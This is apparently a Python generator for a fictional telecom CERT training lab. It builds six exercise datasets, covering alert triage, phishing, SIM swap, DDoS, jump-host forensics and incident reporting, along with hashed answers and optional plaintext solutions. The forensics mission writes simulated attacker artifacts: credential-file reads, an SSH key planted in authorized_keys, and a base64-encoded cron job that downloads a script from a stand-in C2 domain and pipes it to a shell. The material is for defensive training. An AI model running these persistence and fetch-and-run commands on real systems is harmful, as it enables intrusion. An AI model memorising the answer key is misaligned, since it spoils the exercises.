"""Generate all mission data for telco-cert-lab.

Every dataset is fictional and built from a fixed seed, so the same files come
out on every run. Answers are stored only as salted SHA-256 hashes in
tools/answers.json; the plain answers go to a file outside the repo when you
pass --solutions PATH.

    python tools/generate.py
    python tools/generate.py --solutions ../private/SOLUTIONS.md
"""

from __future__ import annotations

import argparse
import base64
import csv
import hashlib
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
MISSIONS = ROOT / "missions"
SALT = "telco-cert-lab:v1"

ANSWERS: dict[str, dict] = {}
SOLUTIONS: list[str] = []


# ---------------------------------------------------------------- helpers

def normalize(value: str, kind: str) -> str:
    value = value.replace("﻿", "").strip().lower().replace(" ", "")
    if kind == "list":
        parts = [p for p in value.split(",") if p]
        return ",".join(sorted(parts))
    return value


def digest(key: str, value: str, kind: str) -> str:
    return hashlib.sha256(f"{SALT}:{key}:{normalize(value, kind)}".encode()).hexdigest()


def answer(mission: str, q: str, prompt: str, value: str, kind: str = "text", hint: str = "") -> None:
    key = f"{mission}.{q}"
    ANSWERS[key] = {"prompt": prompt, "kind": kind, "hash": digest(key, value, kind), "hint": hint}
    SOLUTIONS.append(f"- **{key}** {prompt}\n  `{value}`")


def write_csv(path: Path, header: list[str], rows: list[list]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(header)
        w.writerows(rows)


def iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


DAY = datetime(2026, 11, 14, tzinfo=timezone.utc)


# ---------------------------------------------------------------- mission 1: triage

def mission_triage() -> None:
    d = MISSIONS / "01-night-shift-triage" / "data"
    assets = [
        ("core-dns-01", "recursive DNS resolver", "crown", "active"),
        ("core-dns-02", "recursive DNS resolver", "crown", "active"),
        ("bng-ams-03", "broadband network gateway", "crown", "active"),
        ("hlr-db-01", "subscriber database (HLR/HSS)", "crown", "active"),
        ("crm-app-02", "customer care CRM", "high", "active"),
        ("mail-gw-01", "mail gateway", "high", "active"),
        ("jump-ops-01", "ops jump host", "high", "active"),
        ("vpn-gw-01", "employee VPN", "high", "active"),
        ("web-mijn-01", "customer portal front end", "medium", "active"),
        ("build-ci-04", "CI runner", "medium", "active"),
        ("wiki-int-01", "internal wiki", "low", "active"),
        ("kiosk-shop-117", "store kiosk", "low", "active"),
        ("print-hil-2", "office printer", "low", "active"),
    ]
    write_csv(d / "assets.csv", ["hostname", "role", "criticality", "status"], [list(a) for a in assets])

    alerts = [
        ("A-101", "00:12:04", "Sentinel", "Impossible travel", "vpn-gw-01", "likely"),
        ("A-102", "00:31:40", "Splunk", "SSH brute force", "jump-ops-01", "confirmed"),
        ("A-103", "00:36:02", "Splunk", "SSH brute force", "jump-ops-01", "confirmed"),
        ("A-104", "01:05:17", "IDS", "DNS amplification inbound", "core-dns-01", "likely"),
        ("A-105", "01:40:55", "Sentinel", "Many SIM swaps by one agent", "crm-app-02", "confirmed"),
        ("A-106", "02:02:31", "IDS", "Port scan", "print-hil-2", "unverified"),
        ("A-107", "02:15:09", "Sentinel", "New admin on subscriber DB", "hlr-db-01", "unverified"),
        ("A-108", "02:20:44", "EDR", "Encoded PowerShell", "kiosk-shop-117", "likely"),
        ("A-109", "02:58:12", "EDR", "Credential dumping tool", "lab-test-99", "likely"),
        ("A-110", "03:10:26", "Splunk", "Outbound to known C2", "jump-ops-01", "confirmed"),
        ("A-111", "03:14:50", "Splunk", "Outbound to known C2", "jump-ops-01", "confirmed"),
        ("A-112", "03:30:03", "Sentinel", "Phishing link clicked", "mail-gw-01", "likely"),
        ("A-113", "03:50:38", "IDS", "Port scan", "print-hil-2", "unverified"),
        ("A-114", "04:05:21", "Sentinel", "Route leak announced", "bng-ams-03", "confirmed"),
        ("A-115", "04:40:12", "Splunk", "SSH brute force", "jump-ops-01", "confirmed"),
        ("A-116", "05:02:47", "Sentinel", "Mailbox forwarding rule", "wiki-int-01", "confirmed"),
    ]
    rows = [[a[0], f"2026-11-14T{a[1]}Z", a[2], a[3], a[4], a[5]] for a in alerts]
    write_csv(d / "alerts.csv", ["alert_id", "time_utc", "source", "rule", "host", "confidence"], rows)

    # Apply the rules from the mission brief.
    crit = {a[0]: a[2] for a in assets}
    impact = {"crown": 4, "high": 3, "medium": 2, "low": 1}
    urgency = {"confirmed": 3, "likely": 2, "unverified": 1}
    last_seen: dict[tuple[str, str], datetime] = {}
    dups, p1, unknown, crown_p1 = [], [], [], []
    for a in alerts:
        t = datetime.strptime(a[1], "%H:%M:%S")
        k = (a[3], a[4])
        if k in last_seen and t - last_seen[k] <= timedelta(minutes=10):
            dups.append(a[0])
            last_seen[k] = t
            continue
        last_seen[k] = t
        c = crit.get(a[4])
        if c is None:
            unknown.append(a[0])
            c = "crown"
        score = impact[c] * urgency[a[5]]
        if score >= 9:
            p1.append(a[0])
            if c == "crown":
                crown_p1.append(a[0])
    answer("1", "q1", "Which alerts are P1? (IDs, comma separated)", ",".join(p1), "list",
           "Score = impact x urgency. Drop duplicates first.")
    answer("1", "q2", "How many alerts did you drop as duplicates?", str(len(dups)), hint="Same rule, same host, within 10 minutes of the previous one.")
    answer("1", "q3", "Which alert fired on a host that is not in the inventory?", unknown[0])
    answer("1", "q4", "Which P1 is on a crown jewel and needs the CERT on-call right now?", crown_p1[0])


# ---------------------------------------------------------------- mission 2: phishing

def mission_phish() -> None:
    d = MISSIONS / "02-phish-in-our-name" / "data"
    d.mkdir(parents=True, exist_ok=True)
    link = "https://click.mailtrack.example/r?u=https%3A%2F%2Flogin.nkt-sso.example%2Fadfs%2Fls%3Fuser%3Dj.devries%26ref%3Dpwexpiry"
    html = f"""<html><body style="font-family:Arial">
<p>Beste collega,</p>
<p>Je wachtwoord voor het NKT-netwerk verloopt <b>vandaag om 17:00</b>.
Verleng het nu, anders verlies je toegang tot je mail en VPN.</p>
<p><a href="{link}">Wachtwoord verlengen</a></p>
<p>Met vriendelijke groet,<br>NKT Servicedesk</p>
</body></html>"""
    body = base64.encodebytes(html.encode()).decode()
    eml = f"""Received: from mx-in-02.nkt.example (10.20.0.12) by mail-store-01.nkt.example
 (10.20.1.4) with ESMTP id 4F2A91C; Sat, 14 Nov 2026 03:28:51 +0100
Received: from mail.nkt-it-support.example (203.0.113.77) by mx-in-02.nkt.example
 (10.20.0.12) with ESMTPS id 77B0E21; Sat, 14 Nov 2026 03:28:49 +0100
Received: from [10.9.9.9] (unknown [10.9.9.9]) by mail.nkt-it-support.example
 with ESMTPSA id 1; Sat, 14 Nov 2026 02:28:40 +0000
Authentication-Results: mx-in-02.nkt.example;
 spf=fail (sender IP is 203.0.113.77) smtp.mailfrom=nkt.example;
 dkim=none (message not signed);
 dmarc=fail action=quarantine header.from=nkt.example
From: "NKT Servicedesk" <servicedesk@nkt.example>
Reply-To: <helpdesk@nkt-it-support.example>
To: <j.devries@nkt.example>
Subject: Actie vereist: je wachtwoord verloopt vandaag
Date: Sat, 14 Nov 2026 02:28:38 +0000
Message-ID: <a81f3c2e.4471@nkt-it-support.example>
MIME-Version: 1.0
Content-Type: text/html; charset="utf-8"
Content-Transfer-Encoding: base64

{body}"""
    (d / "reported.eml").write_text(eml, encoding="utf-8", newline="\n")
    answer("2", "q1", "Which IP handed the mail to our gateway? (the first external hop)", "203.0.113.77",
           hint="Received headers are read bottom-up; the top ones are ours.")
    answer("2", "q2", "Which host collects the password? (hostname only)", "login.nkt-sso.example",
           hint="The link is a redirect. URL-decode the u= parameter.")
    answer("2", "q3", "What did DMARC say? (one word)", "fail")
    answer("2", "q4", "Who owns this case: abuse or cert?", "cert",
           hint="Look at who the mail targets and what it tries to steal.")


# ---------------------------------------------------------------- mission 3: SIM swap

def mission_simswap() -> None:
    rng = random.Random(3)
    d = MISSIONS / "03-sim-swap" / "data"
    agents = [f"AG-{n}" for n in rng.sample(range(1000, 9999), 40)]
    bad_agent, bad_store = "AG-4471", "ST-208"
    stores = [f"ST-{n}" for n in rng.sample(range(100, 400), 25)]
    agent_store = {a: rng.choice(stores) for a in agents}
    agent_store[bad_agent] = bad_store
    actions = ["sim_swap", "address_change", "plan_change", "password_reset", "contract_renewal"]
    checks = ["id_document", "id_document", "sms_code", "security_question"]
    rows = []
    start = DAY - timedelta(days=1)
    for _ in range(420):
        t = start + timedelta(seconds=rng.randint(7 * 3600, 21 * 3600 + 86400 * 0))
        if rng.random() < 0.5:
            t += timedelta(days=1)
        ag = rng.choice(agents)
        act = rng.choice(actions)
        ver = rng.choice(checks)
        rows.append([iso(t), ag, agent_store[ag], act, f"+316{rng.randint(10000000, 99999999)}", ver])
    # Two honest overrides with a manager approval, daytime.
    for ag, h in ((agents[3], 10), (agents[17], 15)):
        rows.append([iso(DAY + timedelta(hours=h, minutes=7)), ag, agent_store[ag], "sim_swap",
                     f"+316{rng.randint(10000000, 99999999)}", "override"])
    # The insider: six SIM swaps with override, late evening.
    victim = "+31612345678"
    swap_times = [DAY - timedelta(hours=h) for h in (4.9, 4.2, 3.6, 2.9, 1.7)]
    targets = [f"+316{rng.randint(10000000, 99999999)}" for _ in swap_times]
    victim_swap = DAY - timedelta(minutes=19, seconds=13)
    swap_times.append(victim_swap)
    targets.append(victim)
    for t, m in zip(swap_times, targets):
        rows.append([iso(t.replace(microsecond=0)), bad_agent, bad_store, "sim_swap", m, "override"])
    # Give the bad agent some normal daytime work too.
    for h in (9, 11, 13):
        rows.append([iso(DAY - timedelta(days=1) + timedelta(hours=h, minutes=21)), bad_agent, bad_store,
                     "plan_change", f"+316{rng.randint(10000000, 99999999)}", "id_document"])
    rows.sort(key=lambda r: r[0])
    write_csv(d / "crm_events.csv", ["time_utc", "agent_id", "store_id", "action", "msisdn", "verification"], rows)

    logins = []
    for _ in range(260):
        t = start + timedelta(seconds=rng.randint(0, 2 * 86400))
        logins.append([iso(t), f"+316{rng.randint(10000000, 99999999)}", f"dev-{rng.randint(1000, 9999)}",
                       f"192.0.2.{rng.randint(1, 254)}", "success"])
    victim_dev = "dev-2290"
    for h in (30, 20, 9):
        logins.append([iso(DAY - timedelta(hours=h)), victim, victim_dev, "192.0.2.61", "success"])
    first_new = victim_swap + timedelta(minutes=17, seconds=40)
    logins.append([iso(first_new - timedelta(minutes=2)), victim, "dev-8813", "198.51.100.200", "failed_password"])
    logins.append([iso(first_new), victim, "dev-8813", "198.51.100.200", "success_sms_otp"])
    logins.append([iso(first_new + timedelta(minutes=3)), victim, "dev-8813", "198.51.100.200", "email_changed"])
    logins.sort(key=lambda r: r[0])
    write_csv(d / "portal_logins.csv", ["time_utc", "msisdn", "device_id", "ip", "result"], logins)

    in_window = [t for t in swap_times if victim_swap - t <= timedelta(hours=24)]
    answer("3", "q1", "Which agent swapped the victim's SIM?", bad_agent)
    answer("3", "q2", "How many SIM swaps with override did that agent do in the 24 hours up to the victim's swap?", str(len(in_window)))
    mins = int((first_new - victim_swap).total_seconds() // 60)
    answer("3", "q3", "Whole minutes between the SIM swap and the first successful login from the new device?", str(mins),
           hint="Round down.")
    answer("3", "q4", "Which store should be visited first?", bad_store)


# ---------------------------------------------------------------- mission 4: DDoS

def mission_ddos() -> None:
    rng = random.Random(4)
    d = MISSIONS / "04-ddos-on-a-customer" / "data"
    rows = []
    t0 = DAY + timedelta(hours=1)
    servers = [f"198.18.{rng.randint(0, 255)}.{rng.randint(1, 254)}" for _ in range(60)]
    for _ in range(1800):
        t = t0 + timedelta(seconds=rng.randint(0, 1800))
        cust = f"192.0.2.{rng.randint(1, 254)}"
        r = rng.random()
        if r < 0.55:  # web traffic: server -> customer
            rows.append([iso(t), rng.choice(servers), 443, cust, rng.randint(40000, 65000), "tcp",
                         rng.randint(20_000, 2_000_000), 0])
        elif r < 0.85:  # customer asks our resolver
            rows.append([iso(t), cust, rng.randint(40000, 65000), "10.53.0.1", 53, "udp",
                         rng.randint(60, 90), 1])
        else:  # resolver answers customer
            rows.append([iso(t), "10.53.0.1", 53, cust, rng.randint(40000, 65000), "udp",
                         rng.randint(90, 400), 1])
    # A big but harmless download, as a decoy for "sort by bytes".
    for i in range(6):
        rows.append([iso(t0 + timedelta(minutes=5 * i)), "198.18.7.7", 443, "192.0.2.180", 51515, "tcp",
                     900_000_000, 0])
    victim = "192.0.2.45"
    reflectors = sorted({f"203.0.113.{rng.randint(1, 254)}" for _ in range(400)} |
                        {f"198.51.100.{rng.randint(1, 254)}" for _ in range(60)})
    attack_start = t0 + timedelta(minutes=12)
    per = {}
    for ip in reflectors:
        n = rng.randint(3, 9)
        for _ in range(n):
            b = rng.randint(1_800_000, 4_200_000)
            per[ip] = per.get(ip, 0) + b
            rows.append([iso(attack_start + timedelta(seconds=rng.randint(0, 600))), ip, 53, victim,
                         rng.randint(1024, 65000), "udp", b, 0])
    top = max(per, key=per.get)
    rows.sort(key=lambda r: r[0])
    # packets column: rough bytes/packet, decided after sorting so it is stable
    for r in rows:
        if r[5] == "tcp":
            r[7] = max(1, r[6] // 1400)
        elif r[2] == 53 and r[3] == victim:
            r[7] = max(1, r[6] // 3200)
    write_csv(d / "netflow.csv", ["start_utc", "src_ip", "src_port", "dst_ip", "dst_port", "proto", "bytes", "packets"], rows)

    answer("4", "q1", "Which customer IP is under attack?", victim)
    answer("4", "q2", "Which protocol and source port do the attackers abuse? (format proto/port)", "udp/53")
    answer("4", "q3", "How many unique reflectors take part?", str(len(reflectors)))
    answer("4", "q4", "Which reflector sent the most bytes to the victim?", top)


# ---------------------------------------------------------------- mission 5: jump host

def mission_jumphost() -> None:
    rng = random.Random(5)
    d = MISSIONS / "05-jump-host-forensics" / "data"
    d.mkdir(parents=True, exist_ok=True)
    lines = []

    def log(t: datetime, msg: str) -> None:
        pid = rng.randint(2000, 32000)
        lines.append((t, f"{t.strftime('%b %d %H:%M:%S')} jump-ops-01 sshd[{pid}]: {msg}"))

    base = DAY - timedelta(hours=1)
    for i in range(14):
        log(base + timedelta(minutes=4 * i, seconds=rng.randint(0, 59)),
            f"Accepted publickey for ops-anne from 10.10.4.21 port {rng.randint(40000, 60000)} ssh2: ED25519 SHA256:q2Ln0tYc")
    noisy = "198.51.100.23"
    for i in range(160):
        user = rng.choice(["admin", "root", "test", "oracle", "ubuntu", "pi"])
        log(DAY + timedelta(minutes=20, seconds=i * 7),
            f"Failed password for invalid user {user} from {noisy} port {rng.randint(30000, 60000)} ssh2")
    attacker = "203.0.113.140"
    t = DAY + timedelta(minutes=31, seconds=5)
    for i in range(38):
        log(t + timedelta(seconds=i * 4), f"Failed password for svc_backup from {attacker} port {rng.randint(30000, 60000)} ssh2")
    win = t + timedelta(seconds=38 * 4 + 3)
    log(win, f"Accepted password for svc_backup from {attacker} port 51022 ssh2")
    log(win + timedelta(seconds=1), "pam_unix(sshd:session): session opened for user svc_backup(uid=1003) by (uid=0)")
    log(win + timedelta(minutes=41), f"Accepted publickey for svc_backup from {attacker} port 51877 ssh2: RSA SHA256:Zx91kQ")
    lines.sort(key=lambda x: x[0])
    (d / "auth.log").write_text("\n".join(l for _, l in lines) + "\n", encoding="utf-8", newline="\n")

    c2 = "update.cdn-nkt.example"
    payload = base64.b64encode(f"curl -s http://{c2}/a.sh | sh".encode()).decode()
    history = f"""whoami
id
uname -a
cat /etc/passwd | grep -v nologin
ls -la /opt/backup
cat /opt/backup/.netrc
mkdir -p ~/.ssh
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDf2k... kali@kali" >> ~/.ssh/authorized_keys
(crontab -l 2>/dev/null; echo "*/15 * * * * echo {payload} | base64 -d | sh") | crontab -
ss -tnp
ssh ops-admin@10.10.8.5
history -c
"""
    (d / "svc_backup.bash_history").write_text(history, encoding="utf-8", newline="\n")
    (d / "crontab_svc_backup.txt").write_text(
        f"# file: /var/spool/cron/crontabs/svc_backup\n*/15 * * * * echo {payload} | base64 -d | sh\n",
        encoding="utf-8", newline="\n")

    answer("5", "q1", "Which IP got in?", attacker, hint="One IP only fails. The other one also succeeds.")
    answer("5", "q2", "Which account was taken over?", "svc_backup")
    answer("5", "q3", "Time of the first successful password login (HH:MM:SS, as in the log)", win.strftime("%H:%M:%S"))
    answer("5", "q4", "Which domain does the cron job call home to?", c2, hint="Decode the base64 string.")
    answer("5", "q5", "Which second foothold did the attacker add besides cron? (file path, use ~ for home)", "~/.ssh/authorized_keys")


# ---------------------------------------------------------------- mission 6: report and share

def mission_report() -> None:
    aware_local = "2026-11-14 03:12 CET"
    aware_utc = datetime(2026, 11, 14, 2, 12, tzinfo=timezone.utc)
    answer("6", "q1", f"Aware at {aware_local}. Early warning deadline in UTC? (YYYY-MM-DD HH:MM)",
           (aware_utc + timedelta(hours=24)).strftime("%Y-%m-%d %H:%M"), hint="CET is UTC+1 in November.")
    answer("6", "q2", "Incident notification deadline in UTC? (YYYY-MM-DD HH:MM)",
           (aware_utc + timedelta(hours=72)).strftime("%Y-%m-%d %H:%M"))
    answer("6", "q3", "If you send the notification exactly at that deadline, final report due date? (YYYY-MM-DD)",
           "2026-12-17", hint="One month after the incident notification.")


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--solutions", type=Path, help="write plain answers here (keep it out of the repo)")
    args = ap.parse_args()
    mission_triage()
    mission_phish()
    mission_simswap()
    mission_ddos()
    mission_jumphost()
    mission_report()
    (ROOT / "tools" / "answers.json").write_text(json.dumps(ANSWERS, indent=2) + "\n", encoding="utf-8")
    if args.solutions:
        args.solutions.parent.mkdir(parents=True, exist_ok=True)
        args.solutions.write_text("# Solutions (private)\n\n" + "\n".join(SOLUTIONS) + "\n", encoding="utf-8")
    print(f"generated {len(ANSWERS)} answers")


if __name__ == "__main__":
    main()
